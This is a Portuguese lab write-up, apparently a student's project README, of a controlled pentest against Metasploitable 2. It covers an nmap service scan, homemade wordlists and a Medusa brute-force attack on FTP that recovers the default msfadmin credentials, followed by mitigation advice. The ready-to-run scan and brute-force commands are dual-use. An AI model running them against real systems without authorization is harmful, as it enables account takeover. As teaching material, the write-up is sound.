# 🛡️ Laboratório de Cibersegurança: Enumeração e Força Bruta FTP (Kali Linux vs Metasploitable 2)

> **Aviso Legal:** Este projeto foi realizado estritamente para fins educacionais em um ambiente de laboratório local e totalmente isolado (VirtualBox Host-Only). Nunca execute varreduras ou testes de invasão sem autorização explícita do proprietário do sistema.

---

## 🎯 Objetivo

Simular um cenário prático de **Pentest (Teste de Invasão)** em ambiente controlado, percorrendo as fases de:
1. Montagem e isolamento do laboratório virtual.
2. Reconhecimento e enumeração de serviços com **Nmap**.
3. Criação de *wordlists* customizadas.
4. Ataque de força bruta no serviço **FTP** utilizando o **Medusa**.
5. Validação do acesso obtido.

---

## 🖥️ Ambiente do Laboratório

As máquinas virtuais foram executadas simultaneamente no **Oracle VirtualBox** em rede isolada (`192.168.56.0/24`).

| Função | Sistema | IP / Detalhes |
| :--- | :--- | :--- |
| **Atacante** | Kali Linux (64-bit) | 4284 MB RAM, Chipset PIIX3 |
| **Alvo (MTP)** | Metasploitable 2 (`metasploitable-linux-2.0.0`) | `192.168.56.102` / Disco `Metasploitable.vmdk` (IDE PIIX4) |

> *Boa prática aplicada:* Criação do snapshot `configuraçaoInicial` na VM alvo para rápida restauração do ambiente.

### Configuração do Kali Linux (Atacante)
![Configuração Kali Linux](images/01-kali-config.png)

### Configuração do Metasploitable 2 (Alvo)
![Configuração Metasploitable 2](images/02-metasploitable-config.jpg)

### Máquinas Virtuais em Execução
![VMs em execução no VirtualBox](images/03-virtualbox-vms.png)

---

## 🛠️ Ferramentas Utilizadas

* **Oracle VirtualBox** – Virtualização e isolamento de rede.
* **Nmap 7.993** – Varredura de portas e detecção de versões de serviços.
* **Medusa v2.3** – Ferramenta de força bruta modular e paralela.
* **Cliente FTP (Linux)** – Validação manual das credenciais.

---

## 🚀 Passo a Passo Executado

### 1. Reconhecimento e Varredura de Portas (Nmap)
Foi realizada uma varredura direcionada com detecção de versão (`-sV`) nas principais portas de interesse:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.102

Markdown
**Principais serviços identificados:**
* **21/tcp (FTP):** `vsftpd 2.3.4`
* **22/tcp (SSH):** `OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)`
* **80/tcp (HTTP):** `Apache httpd 2.2.8 ((Ubuntu) DAV/2)`
* **139/tcp & 445/tcp (SMB/NetBIOS):** `Samba smbd 3.X - 4.X (workgroup: WORKGROUP)`

### 2. Teste Manual de Autenticação FTP
Antes do ataque automatizado, foi feito um teste manual de conexão com um usuário inválido (`nn`) para validar o comportamento do serviço:

```bash
ftp 192.168.56.102
# Retorno: 220 (vsFTPd 2.3.4) -> 530 Login incorrect.
3. Criação das Wordlists Customizadas
Foram criadas listas simples de usuários e senhas para o teste:

Bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
4. Ataque de Força Bruta com Medusa e Validação
Com o serviço FTP identificado na porta 21, o Medusa foi executado com 6 threads simultâneas (-t 6):

Bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
Resultado obtido:

Plaintext
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
Em seguida, a credencial encontrada foi testada manualmente via FTP, confirmando o acesso ao servidor (230 Login successful.):

Bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
# 230 Login successful.
🛡️ Recomendações de Mitigação
Para proteger ambientes reais contra esse tipo de ataque:

Desativar serviços legados/inseguros: Substituir FTP (tráfego em texto claro) por SFTP ou FTPS.

Política de senhas fortes: Eliminar senhas padrão e exigir complexidade mínima.

Bloqueio de força bruta: Implementar ferramentas como Fail2ban e limitar tentativas de login.

Atualização de software: Manter serviços como vsftpd, OpenSSH, Apache e Samba sempre atualizados.

Segmentação de rede e Firewall: Expor apenas as portas estritamente necessárias.

👨‍💻 Autor
Roberto Vieira

Estudante de Sistemas de Informação (UNIFACS) | Foco em Cloud, Cibersegurança e Desenvolvimento
